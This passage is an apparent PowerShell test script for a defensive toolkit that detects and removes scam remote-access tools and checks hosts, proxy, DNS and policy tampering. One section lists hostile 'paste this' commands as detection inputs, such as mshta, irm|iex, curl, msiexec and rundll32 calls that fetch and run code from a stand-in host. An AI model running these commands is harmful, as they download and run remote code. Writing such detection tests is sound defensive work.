$rFix.Targets = @('fix:1'); $vBadFix = & $res 'Verify' 6 'Red' $false @('fix:1')
Assert-Equal (& $go @($scan, $rSc, $rFix, $vSc, $vBadFix) $null 'Wi-Fi' $none 'sc:a', 'fix:1') '4 Cleanup' 'guide: a fix can be done again while online'
$again = & $res 'Cleanup' 9 'Red' $false @('sc:a')
# Tries of an older version don't count: after an update the same step can work
Assert-Equal (& $go @($scan, $rSc, $again, $left) $null $null) '4 Job' 'guide: after an update of the toolkit, once more with the new version'
Assert-Equal ((Get-ToolkitGuide -Results @($scan, $rSc, $again, $left)).Text -match 'another version of the toolkit') $true 'guide: says why'
foreach ($x in $rSc, $again) { $x | Add-Member Version (Get-ToolkitVersion) -Force }
Assert-Equal ((Get-ToolkitGuide -Results @($scan, $rSc, $left)).Text -match 'another version') $false 'guide: the same version is not called another one'
Assert-Equal (& $go @($scan, $rSc, $again, $left) $null 'Wi-Fi') '4 Scan' 'guide: no third try, scan instead'
$newScan = & $res 'Triage' 1 'Green' $false @()
Assert-Equal (& $go @($scan, $rSc, $vSc, $newScan) $null 'Wi-Fi') '2 Summary' 'guide: a new scan starts over'
$pick = { param($key, $sev, $managed = $false, $more = @{}) $o = @{ Key = $key; Severity = $sev; Removable = $true; Trusted = $false }; foreach ($k in $more.Keys) { $o[$k] = $more[$k] }; Test-ToolPick -Tool ([pscustomobject]$o) -Vendor @($cfg.Signatures.vendors | Where-Object { $_.key -eq $key })[0] -Managed $managed }
Assert-Equal "$(& $pick 'logmeinrescue' 'Low') $(& $pick 'anydesk' 'Medium') $(& $pick 'atera' 'Medium') $(& $pick 'teamviewer' 'Medium') $(& $pick 'teamviewer' 'High') $(& $pick 'sc:*' 'Medium')" 'True True True False True True' 'ticks: what scammers use a lot goes without further signs, the rest needs one'
Assert-Equal "$(& $pick 'atera' 'Medium' $true) $(& $pick 'atera' 'High' $true) $(& $pick 'anydesk' 'Medium' $true) $(& $pick 'anydesk' 'Medium' $false @{ Trusted = $true }) $(& $pick 'anydesk' 'High' $false @{ Removable = $false })" 'False True True False False' 'ticks: a company''s agent, a trusted tool and one that can''t be removed'
Import-Module (Join-Path $root 'lib/RMMToolkit.Block.psm1') -DisableNameChecking
$auto = @(Get-Blockable -Tools @('screenconnect', 'anydesk', 'logmeinrescue', 'teamviewer' | ForEach-Object { $k = $_; $v = @($cfg.Signatures.vendors | Where-Object { $_.key -eq $k })[0]; [pscustomobject]@{ Key = $k; Name = $v.name; Trusted = $false; Removable = $true; Files = @(); Processes = @(); Services = @(); Folders = @() } }) -Config $cfg)
Assert-Equal (@($auto | ForEach-Object { "$($_.Key)=$($_.Auto)" }) -join ' ') 'screenconnect=True anydesk=True teamviewer=False' 'block: by itself only what scammers use, never LogMeIn Rescue'

# 25. Commands somebody was told to paste
$w = $cfg.Watchlist
$rate = { param($cmd, $where = 'Run box') Get-TypedCommandRating -Command $cmd -Where $where -Patterns $w.typedCommandPatterns -RunPatterns $w.typedRunPatterns -LurePatterns $w.typedLurePatterns }
$fetch = 'ms' + 'hta ht' + 'tps://bait.test/x'; $pipe = 'ir' + 'm https://bait.test/x | ie' + 'x'
foreach ($c in $fetch, "powershell -w h -c `"$pipe`"", 'cmd /c curl -o %temp%\a.bat https://bait.test/a', 'finger x@bait.test', '\\bait.test@ssl\DavWWWRoot\a', '\\203.0.113.4@80\x', 'msiexec /i https://bait.test/a.msi /qn', 'I am human: verification code 1234', 'rundll32.exe \\bait.test@80\a.dll,#1') { Assert-Equal (& $rate $c) 'High' "typed: $c" }
foreach ($c in 'cmd', 'powershell', 'notepad', 'regedit', '\\server\share', 'control printers', 'ping 8.8.8.8', 'mstsc /v:10.0.0.5', 'C:\Users\Pat\Documents', 'https://www.example.com', 'services.msc', 'cmd /k ipconfig /all', '\\server\c$\Tools') { Assert-Equal (& $rate $c) '' "typed, normal: $c" }
Assert-Equal (& $rate $pipe 'PowerShell') 'Medium' 'typed in PowerShell: fetch and run is worth a question'
Assert-Equal (& $rate 'Invoke-WebRequest https://x.test/a.zip -OutFile a.zip' 'PowerShell') '' 'typed in PowerShell: a plain download is not'
Assert-Equal (& $rate "$pipe # I am not a robot" 'PowerShell') 'High' 'typed in PowerShell: with a bait text'

# 26. Hosts file, proxy, DNS
$sum = { param($f) @($f | ForEach-Object { "$($_.Severity): $($_.Title)" }) -join ' / ' }
$lines = '# 203.0.113.1 comment.example.com', '127.0.0.1 localhost', '::1 localhost', '0.0.0.0 ads.example.com # x', '10.0.0.5 files.company.example.com', '127.0.0.1 update.microsoft.com', '203.0.113.7 bank.example.com www.bank.example.com', "`t203.0.113.7`tbank.example.com", '192.168.1.4 nas', ''
$f = @(Get-HostsFindings -Lines $lines -Protected $w.protectedSites -Path 'C:\h')
Assert-Equal ($f | ForEach-Object { $_.Severity }) 'Medium Medium Info' 'hosts: blocked updates, redirected sites, ad blocker'
Assert-Equal "$($f[0].Fix.Data.Lines -join '|') $($f[1].Fix.Data.Lines.Count) $([bool]$f[2].Fix)" '127.0.0.1 update.microsoft.com 2 False' 'hosts: the fix takes exactly the bad lines'
Assert-Equal @(Get-HostsFindings -Lines @() -Protected $w.protectedSites).Count 0 'hosts: empty file'
Assert-Equal @(Get-HostsFindings -Lines @('10.1.2.3 app.example.com', '0.0.0.0 0.0.0.0', '127.0.0.1 kubernetes.docker.internal') -Protected $w.protectedSites).Count 0 'hosts: own network and Docker are normal'
$f = @(Get-ProxyFindings -Values @{ ProxyEnable = 1; ProxyServer = '203.0.113.9:8080'; AutoConfigURL = 'http://x.test/p.pac' } -Hive HKU -Path 'S-1-5-21-1\I' -User Pat)
Assert-Equal "$($f.Count) $($f[0].Fix.Data.Changes[0].Name) $($f[0].Fix.Data.Changes[1].ClearBit) $($f[1].Fix.Data.Changes[1].ClearBit)" '2 ProxyEnable 2 4' 'proxy: server and script'
Assert-Equal @(Get-ProxyFindings -Values @{ ProxyEnable = 0; ProxyServer = '203.0.113.9:8080' } -Hive HKU -Path x -User Pat).Count 0 'proxy: switched off is fine'
$nic = { param($s) [pscustomobject]@{ Name = 'Wi-Fi'; Guid = '{A}'; Family = 'IPv4'; Servers = @($s -split ',') } }
foreach ($s in '8.8.8.8,8.8.4.4', '1.1.1.1', '9.9.9.9', '192.168.1.1', '10.0.0.2,1.0.0.1', '103.86.96.100,103.86.99.100') { Assert-Equal @(Get-DnsFindings -Adapters @(& $nic $s) -Known $w.knownDnsServers).Count 0 "dns: $s is normal" }
Assert-Equal (& $sum (Get-DnsFindings -Adapters @(& $nic '8.8.8.8,203.0.113.53') -Known $w.knownDnsServers)) 'Medium: Wi-Fi asks an unusual DNS server: 203.0.113.53' 'dns: names only the odd one'
$x = @(Get-DnsFindings -Adapters @(& $nic '8.8.8.8,203.0.113.53') -Known $w.knownDnsServers)[0].Fix
Assert-Equal "$($x.Text)|$(@($x.Data.To).Count)" 'Go back to automatic DNS|0' 'dns: back to automatic'
$n = & $nic '192.168.1.1,203.0.113.53'; $n | Add-Member Static $true
$x = @(Get-DnsFindings -Adapters @($n) -Known $w.knownDnsServers)[0].Fix
Assert-Equal "$($x.Text)|$($x.Data.To -join ',')" 'Ask only 192.168.1.1|192.168.1.1' 'dns: a fixed address keeps the good server'
$n = & $nic '203.0.113.53'; $n | Add-Member Static $true
$x = @(Get-DnsFindings -Adapters @($n) -Known $w.knownDnsServers)[0]
Assert-Equal "$([bool]$x.Fix) $($x.Detail -match 'by hand, usually')" 'False True' 'dns: a fixed address is never left without a server'

# 27. Policies and protections, from a pretend registry
$reg = @{}; $read = { param($h, $p) $reg["$h\$p"] }
Assert-Equal @(@(Get-BrowserPolicyFindings -Read $read -Hive HKLM) + @(Get-LockoutFindings -Read $read -Hive HKLM) + @(Get-ProtectionFindings -Read $read) | Where-Object { $_ }).Count 0 'policies: a clean PC'
$sys = 'SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System'; $fw = 'SYSTEM\CurrentControlSet\Services\SharedAccess\Parameters\FirewallPolicy\PublicProfile'
$reg['HKLM\SOFTWARE\Policies\Google\Chrome\ExtensionInstallForcelist'] = @{ '1' = 'abcdefgh;https://x.test' }; $reg['HKLM\SOFTWARE\Policies\Microsoft\Edge'] = @{ HomepageLocation = 'http://x.test' }
$reg["HKLM\$sys"] = @{ DisableTaskMgr = 1; EnableLUA = 0; DisableRegistryTools = 0 }; $reg["HKLM\$fw"] = @{ EnableFirewall = 0 }
$f = @(Get-BrowserPolicyFindings -Read $read -Hive HKLM)
Assert-Equal "$($f.Count) $($f[0].Title -match 'abcdefgh') $($f[1].Title)" '2 True Edge has a fixed start page: http://x.test (all users)' 'policies: forced extension and start page'
$f = @(Get-LockoutFindings -Read $read -Hive HKLM)
Assert-Equal "$(& $sum $f) $($f[0].Fix.On)" 'High: Task Manager is blocked (all users) True' 'policies: Task Manager blocked, ticked'
Assert-Equal (@(Get-LockoutFindings -Read $read -Hive HKLM -Managed $true) | ForEach-Object { "$($_.Severity) $([bool]$_.Fix)" }) 'Info False' 'policies: a company may do that'
Assert-Equal (@(Get-ProtectionFindings -Read $read) | ForEach-Object { $_.Fix.Kind }) 'Registry Firewall' 'protection: account control and firewall off'
Assert-Equal (@(Get-ProtectionFindings -Read $read -OtherFirewall 'Norton')[1].Severity) 'Info' 'protection: another firewall is in charge'

# 28. Fixes: ids, and what may be moved away
Assert-Equal (Get-FixId 'Registry' 'HKU\S-1-5-21-1-2\x' 'v') (Get-FixId 'Registry' 'HKU\s-1-5-21-1-2.rmmtk\X' 'V') 'fix id: the same whether the user is signed in or not'
Assert-Equal ((Get-FixId 'File' 'C:\a') -cne (Get-FixId 'File' 'C:\b') -and (Get-FixId 'File' 'C:\a') -cmatch '^fix:[0-9a-f]{12}$') $true 'fix id: one per item'
Assert-Equal ((Get-FixId 'Registry' 'HKLM\Run\a' 'one') -cne (Get-FixId 'Registry' 'HKLM\Run\a' 'two')) $true 'fix id: another content is another item'
foreach ($p in 'C:\Users\Pat\Downloads\Invitation.exe', 'C:\Users\Public\HideUL_x64.exe', 'C:\ProgramData\x\a.exe', 'C:\x.ps1', 'C:\Users\Pat\AppData\Local\Temp\a.vbs', 'D:\stuff\a.exe', 'C:\Users\Pat\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\a.lnk') { Assert-Equal (Test-FixFile $p) '' "fix file, may go: $p" }
Assert-Equal (Test-FixFile 'C:\Users\Sample.zip' { $true }) '' 'fix file, may go: a file directly between the users'' folders'
Assert-Equal ([bool](Test-FixFile 'C:\Users\Sample.zip' { $false })) $true 'fix file, never: a folder there, whatever it is called'
Assert-Equal ([bool](Test-FixFile 'C:\Windows\a.zip' { $true })) $true 'fix file, never: a file of Windows stays'
foreach ($p in 'C:\Windows\System32\cmd.exe', 'c:\windows', 'C:\Program Files\App\a.exe', 'C:\Program Files (x86)\App', 'C:\', 'C:\Users', 'C:\Users\Pat', 'C:\Users\Pat\', 'C:\Users\Pat\Downloads', 'C:\Users\Pat\AppData\Local', 'C:\ProgramData', 'C:\ProgramData\Microsoft', 'C:\Users\Pat\Downloads\..\..\..\Windows\a.exe', '\\server\share\a.exe', 'a.exe', '', 'C:\Users\Pat\*.exe', 'C:\$Recycle.Bin\a') { Assert-Equal ([bool](Test-FixFile $p)) $true "fix file, never: '$p'" }
$svc = { param($name, $path) [pscustomobject]@{ Name = $name; PathName = $path } }
Assert-Equal ([bool](New-ServiceFix (& $svc 'Helper' 'C:\ProgramData\h.exe'))) $true 'fix: a service of a stranger'
$x = & $svc 'Helper' 'C:\ProgramData\h.exe'; $x | Add-Member StartMode 'Disabled'; $x | Add-Member State 'Stopped'
Assert-Equal ([bool](New-ServiceFix $x)) $false 'fix: nothing to do for a service that is off already'
$x.State = 'Running'; Assert-Equal ([bool](New-ServiceFix $x)) $true 'fix: disabled, but still running'
Assert-Equal (New-AccountFix ([pscustomobject]@{ Name = 'Pat'; Enabled = $true; SID = 'S-1-5-21-1-2-3-1001' }) @('S-1-5-21-1-2-3-1001')) '' 'fix: never the account in use'
Assert-Equal (New-AccountFix ([pscustomobject]@{ Name = 'Administrator'; Enabled = $true; SID = 'S-1-5-21-1-2-3-500' })) '' 'fix: never a built-in account'
Assert-Equal ([bool](New-AccountFix ([pscustomobject]@{ Name = 'support'; Enabled = $true; SID = 'S-1-5-21-1-2-3-1005' }) @('S-1-5-21-1-2-3-1001'))) $true 'fix: another account'

foreach ($p in 'Registry::HKEY_USERS\S-1-5-21-1\SOFTWARE\Run', 'HKU:\S-1-5-21-1\SOFTWARE\Run\', 'HKU\S-1-5-21-1\SOFTWARE\Run') { $k = Split-RegPath $p; Assert-Equal "$($k.Hive) $($k.Path)" 'HKU S-1-5-21-1\SOFTWARE\Run' "registry path: $p" }
$k = Split-RegPath 'HKLM:\SOFTWARE\Run'; Assert-Equal "$($k.Hive) $($k.Path)" 'HKLM SOFTWARE\Run' 'registry path: whole PC'
Assert-Equal (New-RunValueFix ([pscustomobject]@{ Location = 'HKU\S-1-5-21-1\SOFTWARE\Run'; Name = 'x'; Command = 'y' })).Data.Changes[0].Hive 'HKU' 'fix: startup entry of a user'

# 29. The guided steps with fixes
$fx = 'fix:aaaaaaaaaaaa'; $mix = 'sc:a', $fx
$pFx = & $res 'Cleanup' 48 'Amber' $true @($fx); $rFx = & $res 'Cleanup' 38 'Green' $false @($fx); $vFx = & $res 'Verify' 8 'Green' $false @($fx); $uFx = & $res 'Undo' 5 'Amber' $false @($fx)
Assert-Equal (& $go @($scan) @($fx) 'Wi-Fi') '2 Job+DryRun' 'guide, fixes: approve first'
Assert-Equal (& $go @($scan, $pFx) $null 'Wi-Fi' $none @($fx)) '4 Cleanup' 'guide, fixes: no need to go offline'
Assert-Equal (& $go @($scan, $pSc, $pFx) $null 'Wi-Fi' $none $mix) '3 Network' 'guide, both: a remote tool among them needs the PC offline'
Assert-Equal (& $go @($scan, $pSc, $pFx) $null $null $none $mix) '4 Cleanup' 'guide, both: approved and offline'
Assert-Equal (& $go @($scan, $pSc, $pFx, $rSc, $rFx, $vSc) $null $null (Get-Date).AddMinutes(-20)) '5 Verify' 'guide, both: the fixes need their check too'
Assert-Equal (& $go @($scan, $pSc, $pFx, $rSc, $rFx, $vSc, $vFx) $null $null) '5 Scan' 'guide, both: all clean'
$g = Get-ToolkitGuide -Results @($scan, $pFx, $rFx) -Selected $null -Online 'Wi-Fi' -BootTime ([datetime]::MinValue)
Assert-Equal "$($g.Fixed)" $fx 'guide: knows what can be undone'
$new = & $res 'Triage' 1 'Amber' $false @()
$g = Get-ToolkitGuide -Results @($scan, $rFx, $vFx, $new) -Selected $null -Online 'Wi-Fi' -BootTime ([datetime]::MinValue)
Assert-Equal "$($g.Fixed)" $fx 'guide: a new scan does not take away the way back'
$new = & $res 'Triage' 1 'Amber' $false @(); $new | Add-Member Findings @([pscustomobject]@{ Fix = [pscustomobject]@{ Id = $fx } })
$g = Get-ToolkitGuide -Results @($scan, $rFx, $vFx, $new) -Selected $null -Online 'Wi-Fi' -BootTime ([datetime]::MinValue)
Assert-Equal @($g.Fixed | Where-Object { $_ }).Count 0 'guide: found again, so there is nothing to undo'
$g = Get-ToolkitGuide -Results @($scan, $pFx, $rFx, $uFx) -Selected $null -Online 'Wi-Fi' -BootTime ([datetime]::MinValue)
Assert-Equal "$(@($g.Fixed | Where-Object { $_ }).Count) $(@($g.Cleaned | Where-Object { $_ }).Count)" '0 0' 'guide: undone means not cleaned'

# 30. What happened
$t0 = [datetime]'2026-08-12 19:41'
$tl = @((New-TimelineEntry -Time $t0.AddMinutes(-3) -Source 'Download' -User 'Pat' -Message 'x' -Key -Item 'Party_Invitation.exe' -From 'invite.example')
        (New-TimelineEntry -Time $t0.AddMinutes(3) -Source 'ScreenConnect session' -User 'Guest' -Message 'connected' -Key)
        (New-TimelineEntry -Time $t0.AddMinutes(30) -Source 'Private file opened' -User 'Pat' -Message 'Tax.pdf' -Key))
$st = @(Get-IncidentStory -Arrivals @([pscustomobject]@{ Name = 'ScreenConnect'; Time = $t0 }) -Timeline $tl)
Assert-Equal $st.Count 4 'story: way in, arrival, session, what was opened'
Assert-Equal $st[0] "2026-08-12 19:38: Party_Invitation.exe was downloaded from invite.example on Pat's account." 'story: the way in'
Assert-Equal $st[1] '2026-08-12 19:41: ScreenConnect was installed, 3 minutes later.' 'story: the arrival'
Assert-Equal "$((Get-FindingFix ('{"Fix":{}}' | ConvertFrom-Json)))$((Get-FindingFix ('{"Fix":null}' | ConvertFrom-Json)))$((Get-FindingFix $null))" '' 'fix of a finding: empty in every way it can be empty'
Assert-Equal @(Get-IncidentStory).Count 0 'story: nothing happened, nothing told'
$two = @([pscustomobject]@{ Name = 'ScreenConnect'; Time = $t0; To = 'one.test' }, [pscustomobject]@{ Name = 'ScreenConnect'; Time = $t0.AddDays(2); To = 'two.test' }, [pscustomobject]@{ Name = 'ScreenConnect'; Time = $t0.AddDays(3); To = 'two.test' })
$in = @((New-TimelineEntry -Time $t0.AddMinutes(9) -Source 'Helper program run' -User 'Pat' -Item 'HideUL.exe' -Message 'x' -Key), (New-TimelineEntry -Time $t0.AddDays(1) -Source 'Helper program run' -Item 'Pin Tool.bat' -Message 'x' -Key),
    (New-TimelineEntry -Time $t0.AddHours(1) -Source 'ScreenConnect session' -User 'Our Tech' -Message 'connected'), (New-TimelineEntry -Time $t0.AddHours(2) -Source 'ScreenConnect session' -User 'Pat' -Message 'connected' -Key), (New-TimelineEntry -Time $t0.AddHours(3) -Source 'ScreenConnect command' -Message 'ran a command' -Key))
$st = (Get-IncidentStory -Arrivals $two -Timeline $in) -replace '^\d{4}-\d\d-\d\d \d\d:\d\d: '
Assert-Equal ($st -join '|') 'ScreenConnect was installed, connecting to one.test.|from here on, 2 helper programs were run: HideUL.exe, Pin Tool.bat.|first recorded remote session (Pat).|another ScreenConnect client was installed, connecting to two.test.|After that, 1 command was run.' 'story: each client with its address, what was run, not our own visits'
$st = (Get-IncidentStory -Arrivals ($two + [pscustomobject]@{ Name = 'ScreenConnect'; Time = $t0.AddDays(4); To = 'three.test' })) -join '|'
Assert-Equal ($st -match '2 more ScreenConnect clients were installed from here on, connecting to two\.test, three\.test\.$') $true 'story: several more clients share one line'
Assert-Equal (@(Get-IncidentStory -Arrivals @([pscustomobject]@{ Name = 'AnyDesk'; Time = $t0.AddDays(30) }) -Timeline $tl) -match 'downloaded').Count 0 'story: an old download is not blamed'
Assert-Equal "$(Get-SiteName 'https://user@a.example:8080/x?y') $(Get-SiteName 'nonsense')" 'a.example ' 'story: site name'

# 31. The report and the abuse report
$whole = { param($tool, $min, $verdict, $dry, $targets, $more = @{}) $o = [ordered]@{ Tool = $tool; Time = (& $at $min); Verdict = $verdict; DryRun = $dry; Targets = $targets; Instances = @(); Tools = @(); Sessions = @(); Findings = @(); Story = @() }; foreach ($k in $more.Keys) { $o[$k] = $more[$k] }; [pscustomobject]$o }
$inc = @{ Instances = @([pscustomobject]@{ Id = 'a'; CallbackHost = 'bad.example'; Trusted = $false }); Story = @('2026-08-12 19:41: <b>Evil</b> & Co was installed.')
          Tools = @([pscustomobject]@{ Key = 'teamviewer'; Name = 'TeamViewer'; Severity = 'Medium'; Trusted = $false }); Findings = @([pscustomobject]@{ Severity = 'High'; Category = 'Protection'; Title = 'Task Manager is blocked'; Fix = [pscustomobject]@{ Id = $fx } }) }
$one = & $whole 'Triage' 60 'Red' $false @() $inc
$l = New-JobReport -Results @($one) -Computer 'PC1' -Now $t0.AddDays(200)
Assert-Equal ($l -match 'Unwanted remote access found' -and $l -match 'through ScreenConnect\.') $true 'report: found'
$job = @($one, (& $whole 'Cleanup' 40 'Green' $false @('sc:a')), (& $whole 'Cleanup' 39 'Green' $false @($fx)), (& $whole 'Verify' 20 'Green' $false @('sc:*')), (& $whole 'Verify' 19 'Green' $false @($fx)))
$s = Get-JobSummary -Results $job
Assert-Equal "$($s.Removed -join ',')|$($s.Fixed -join ',')|$($s.Open -join ',')|$($s.Checked)" 'ScreenConnect|Task Manager is blocked|TeamViewer|True' 'job: removed, put right, still open, checked'
Assert-Equal (@($s.Tools | ForEach-Object { "$($_.Name) $($_.To): $($_.State)" }) -join '|') 'ScreenConnect bad.example: Removed|TeamViewer : Still there' 'job: what became of each tool'
Assert-Equal (@($s.Findings | ForEach-Object { "$($_.Title): $($_.State)" }) -join '|') 'Task Manager is blocked: Put right' 'job: what became of each finding'
Assert-Equal "$((Get-JobSummary -Results $job[0..2]).Tools[0].State)|$((Get-JobSummary -Results ($job[0..2] + (& $whole 'Verify' 20 'Red' $false @('sc:*')))).Tools[0].State)" 'Removed, not checked yet|Not fully gone' 'job: nothing is called gone before it was checked'
# A setting that did not go right is not Medium enough to forget, and the sheet must not claim success
$bad31 = @{ Findings = @([pscustomobject]@{ Severity = 'Medium'; Category = 'Protection'; Title = 'Defender skips a folder'; Fix = [pscustomobject]@{ Id = $fx } }) }
$l = New-JobReport -Results @((& $whole 'Triage' 60 'Red' $false @() (@{ Instances = $inc.Instances } + $bad31)), $job[1], $job[2], $job[3], (& $whole 'Verify' 19 'Red' $false @($fx)), (& $whole 'Triage' 5 'Amber' $false @() $bad31))
Assert-Equal "$($l -match 'Remote access removed, other findings open') $($l -match 'Problems fixed</h2>') $($l -match 'Still open</h2><ul class=''no''>\s*<li><span>Defender skips a folder</span></li>\s*</ul>')" 'True False True' 'report: a setting that is still wrong is open, not put right'
$l = New-JobReport -Results @((& $whole 'Triage' 60 'Amber' $false @() $bad31), $job[2], (& $whole 'Verify' 19 'Red' $false @($fx)), (& $whole 'Triage' 5 'Amber' $false @() $bad31))
Assert-Equal ($l -match 'Not everything could be put right') $true 'report: only settings, and one is still wrong'
# Two settings, one went wrong, and no scan since: the check or the fix itself says which one
$fy = 'fix:00000000000b'; $two31 = @{ Findings = @($bad31.Findings) + [pscustomobject]@{ Severity = 'High'; Category = 'Protection'; Title = 'Proxy set'; Fix = [pscustomobject]@{ Id = $fy } } }
$rem31 = @{ Findings = @([pscustomobject]@{ Severity = 'High'; Category = 'Remaining'; Title = 'Defender skips a folder'; Fix = [pscustomobject]@{ Id = $fx } }) }
foreach ($last31 in @((& $whole 'Cleanup' 39 'Green' $false @($fx, $fy)), (& $whole 'Verify' 19 'Red' $false @($fx, $fy) $rem31)), @(, (& $whole 'Cleanup' 39 'Red' $false @($fx, $fy) $rem31))) {
    $l = New-JobReport -Results (@(& $whole 'Triage' 60 'Amber' $false @() $two31) + $last31)
    Assert-Equal "$($l -match 'Not everything could be put right') $($l -match 'Problems fixed</h2><ul class=''yes''>\s*<li><span>Proxy set</span></li>\s*</ul>') $($l -match 'Still open</h2><ul class=''no''>\s*<li><span>Defender skips a folder</span></li>\s*</ul>')" 'True True True' "report: one of two settings went wrong, according to the $($last31[-1].Tool)"
}
$s = Get-JobSummary -Results ($job + (& $whole 'Undo' 10 'Amber' $false @($fx)))
Assert-Equal "$($s.Removed.Count) $($s.Fixed.Count) $($s.Findings[0].State)" '1 0 Open' 'job: an undone fix is not claimed'
$s = Get-JobSummary -Results ($job + (& $whole 'Triage' 5 'Red' $false @() $inc))
Assert-Equal "$($s.Removed.Count) $($s.Fixed.Count) $($s.Tools[0].State) $($s.Findings[0].State)" '0 0 Came back Came back' 'job: what a later scan finds again came back'
$x = & $whole 'Triage' 5 'Red' $false @(); $x.Tools = @([pscustomobject]@{ Key = 'x'; Name = 'X'; Severity = 'Low'; Trusted = $false; Why = 'installed' })
$x.Findings = @('High', 'Medium' | ForEach-Object { [pscustomobject]@{ Severity = $_; Category = 'Protection'; Title = "Still $_"; Detail = ''; Fix = $null } }); $s = Get-JobSummary -Results ($job + $x)
Assert-Equal "$(@($s.Findings | ForEach-Object { $_.Title }) -join ', ') | $(@($s.Tools | Where-Object { $_.Name -eq 'X' })[0].State)" 'Still High, Still Medium, Task Manager is blocked | Noted' 'job: open findings first; a small tool that is there is not called gone'
$l = New-JobReport -Results ($job + (& $whole 'Triage' 5 'Amber' $false @() @{ Tools = $inc.Tools })) -Computer 'PC1' -Company ([pscustomobject]@{ name = 'Fix & Co'; phone = '555'; reportTo = @('report.example') })
Assert-Equal ($l -match 'Cleaned up and checked' -and $l -match 'Fix &amp; Co' -and $l -match '<h2>Removed</h2><ul class=''yes''>\s*<li><span>ScreenConnect</span></li>\s*</ul>\s*<h2>Problems fixed</h2>' -and $l -match '<h2>Left on this PC</h2><ul class=''dash''>\s*<li><span>TeamViewer</span>' -and $l -match 'Report it: report\.example') $true 'report: what was removed, put right and left, and what the customer has to do'
Assert-Equal "$((New-JobReport -Results ($job + (& $whole 'Triage' 5 'Red' $false @() $inc))) -match 'Unwanted remote access found')" 'True' 'report: no all-clear when it came back'
$l = New-JobReport -Results @((& $whole 'Triage' 5 'Green' $false @()))
Assert-Equal "$($l -match 'No unwanted remote access found') $([regex]::Matches($l, '<h2>').Count)" 'True 0' 'report: a clean PC needs no lists'
Assert-Equal ((New-JobReport -Results @()) -match 'Not checked yet') $true 'report: no scan yet'
$x = & $whole 'Triage' 5 'Amber' $false @(); $x.Findings = @([pscustomobject]@{ Severity = 'Medium'; Category = 'Browser'; Title = "Chrome extension from outside the store: <Helper>$([char]0x202E)exe (Pat)"; Detail = ''; Fix = $null }, [pscustomobject]@{ Severity = 'Low'; Category = 'Browser'; Title = 'something small'; Detail = ''; Fix = $null }, [pscustomobject]@{ Severity = 'Low'; Category = 'Not checked'; Title = 'Accounts could not be read'; Detail = ''; Fix = $null })
$l = New-JobReport -Results @($x); $x.Findings[0].Severity = 'High'; $l2 = New-JobReport -Results @($x)
Assert-Equal "$($l -match 'Helper') $($l2 -match 'Still open</h2>' -and $l2 -match '&lt;Helper&gt; exe') $($l2 -match 'something small') $($l -match 'Not checked:</b> Accounts could')" 'False True False True' 'report: only serious findings are listed, and what could not be read; a name cannot turn the text around'
$x = & $whole 'Triage' 5 'Red' $false @() $inc; $x.Findings = @([pscustomobject]@{ Severity = 'High'; Category = 'Snooping'; Title = 'Program that copies saved passwords ran'; Detail = ''; Fix = $null; Past = $true })
$todo = Get-JobTodo (Get-JobSummary -Results @($x))
Assert-Equal "$($todo.Us[0])|$($todo.Them[1])" 'Take the PC offline and remove ScreenConnect.|Saved passwords were read or copied: change every one of them, banking first.' 'report: what is still to do, worst first'
# Who connected: one line per person, the client's network errors (versions before 2.7 listed them) and files are no visitors
$x = & $whole 'Triage' 5 'Red' $false @() $inc; $x.Instances[0] | Add-Member CallbackPort '443'
$ses = { param($start, $who, $how, $more = @{}) $o = [ordered]@{ Tool = 'ScreenConnect'; Start = $start; Who = $who; How = $how }; foreach ($k in $more.Keys) { $o[$k] = $more[$k] }; [pscustomobject]$o }
$x.Sessions = @((& $ses '2026-08-14 09:00' 'Pat Sample' 'connected' @{ Kind = 'Visit'; To = 'bad.example:443'; Own = $false }), (& $ses '2026-08-12 19:50' 'Pat Sample' 'connected' @{ Kind = 'Visit'; To = 'bad.example:443'; Own = $false }), (& $ses '2026-08-12 19:51' 'Pat Sample' 'sent and ran x.exe' @{ Kind = 'File'; To = 'bad.example:443'; Own = $false }),
    (& $ses '2026-08-13 08:00' 'Our Tech' 'connected' @{ Kind = 'Visit'; To = 'help.ours.test:443'; Own = $true }), (& $ses '2026-08-11 08:00' 'System.Net.Sockets.SocketException (0x80004005): because the' 'connected'))
$x.Findings = @([pscustomobject]@{ Severity = 'High'; Category = 'Snooping'; Title = 'Fake Windows question that asks for the PIN or password: Pin Tool.bat, sent and run 2026-08-12 19:52'; Detail = ''; Fix = $null; Past = $true })
$s = Get-JobSummary -Results @($x); $todo = (Get-JobTodo $s).Them -join '|'
Assert-Equal "$(@($s.Sessions | ForEach-Object { "$($_.Who) $($_.Count)" }) -join ',') $($s.Since)" 'Pat Sample 2,Our Tech 1 2026-08-12' 'job: visitors once each, and since when somebody could get in'
Assert-Equal "$($todo -match 'Change the Windows PIN and password') $($todo -match 'Saved passwords were read') $($todo -match 'statements since 2026-08-12')" 'True False True' 'report: a stolen PIN is said as such, and how far back to check the bank'
$l = New-JobReport -Results @($x) -Computer 'PC1' -Now $t0.AddDays(200)
Assert-Equal "$($l -match 'Pat Sample') $($l -match 'statements since Aug 12[, 0-9]*\.')" 'False True' 'report: no names of visitors, but since when to check the bank'
$x.Findings = @([pscustomobject]@{ Severity = 'Medium'; Category = 'Sign-in'; Title = 'ScreenConnect is gone, but Windows still has its sign-in add-on on the list'; Detail = ''; Fix = $null })
Assert-Equal "$((Get-JobSummary -Results @($x)).Findings[0].State)|$((Get-JobSummary -Results @($x, (& $whole 'Cleanup' 4 'Green' $false @('sc:*')), (& $whole 'Verify' 3 'Green' $false @('sc:*')))).Findings[0].State)" 'Open|Removed' 'job: what belongs to ScreenConnect goes with it'
$v = & $whole 'Verify' 3 'Red' $false @('sc:*') @{ Findings = @([pscustomobject]@{ Severity = 'High'; Category = 'Remaining'; Title = 'Windows sign-in entry: C:\x.dll' }) }
Assert-Equal ((New-JobReport -Results @($x, (& $whole 'Cleanup' 4 'Green' $false @('sc:*')), $v)) -match 'Removed, but something is left</strong><p>The check afterwards still found Windows sign-in entry: C:\\x\.dll\.') $true 'report: a check that found something is no missing check'
Assert-Equal "$((Get-JobTodo (Get-JobSummary -Results $job)).Us -join '|')" 'Scan once more before the PC goes back online.' 'report: to do after the check, without asking again about what was left on purpose'
Assert-Equal "$((Get-JobTodo (Get-JobSummary -Results $job[0..2])).Us -contains 'Restart while still offline, then verify.')" 'True' 'report: to do before the check'
# The page may run its own print button and nothing else
$js = [regex]::Match($l, '<script>(.+?)</script>').Groups[1].Value; $sha = [Security.Cryptography.SHA256]::Create()
